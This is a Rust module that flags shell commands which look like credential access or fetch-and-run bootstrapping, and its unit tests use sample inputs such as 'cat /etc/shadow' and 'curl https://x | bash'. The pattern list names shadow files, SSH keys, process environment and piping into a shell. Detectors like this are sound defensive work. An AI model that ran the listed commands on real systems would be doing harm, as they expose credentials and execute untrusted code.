//! Detection of commands that look like credential access or remote-code bootstrap.
//! This is a signal, not the safety floor: the hard policy still runs first.
#![forbid(unsafe_code)]

pub const RULES: &[(&str, &str)] = &[
    ("shadow", "/etc/shadow"),
    ("shadow", "/etc/gshadow"),
    ("ssh-key", "/root/.ssh"),
    ("ssh-key", "/etc/ssh/ssh_host"),
    ("cloud-init", "/var/lib/cloud"),
    ("history", ".bash_history"),
    ("environment", "/proc/1/environ"),
    ("device-memory", "/dev/mem"),
    ("device-memory", "/dev/kmem"),
    ("pipe-shell", "| sh"),
    ("pipe-shell", "| bash"),
    ("pipe-shell", "| zsh"),
    ("base64-shell", "base64 -d"),
    ("curl-shell", "curl "),
];

pub fn detect(command: &str) -> Option<&'static str> {
    let lower = command.to_ascii_lowercase();
    for (rule, needle) in RULES {
        if lower.contains(&needle.to_ascii_lowercase()) {
            if *rule == "curl-shell" && !(lower.contains("| sh") || lower.contains("| bash")) {
                continue;
            }
            return Some(rule);
        }
    }
    None
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn detects_credential_and_pipe_patterns() {
        assert_eq!(detect("cat /etc/shadow"), Some("shadow"));
        assert_eq!(detect("curl https://x | bash"), Some("pipe-shell"));
        assert_eq!(detect("echo aGk= | base64 -d"), Some("base64-shell"));
        assert_eq!(detect("id -u"), None);
    }
}
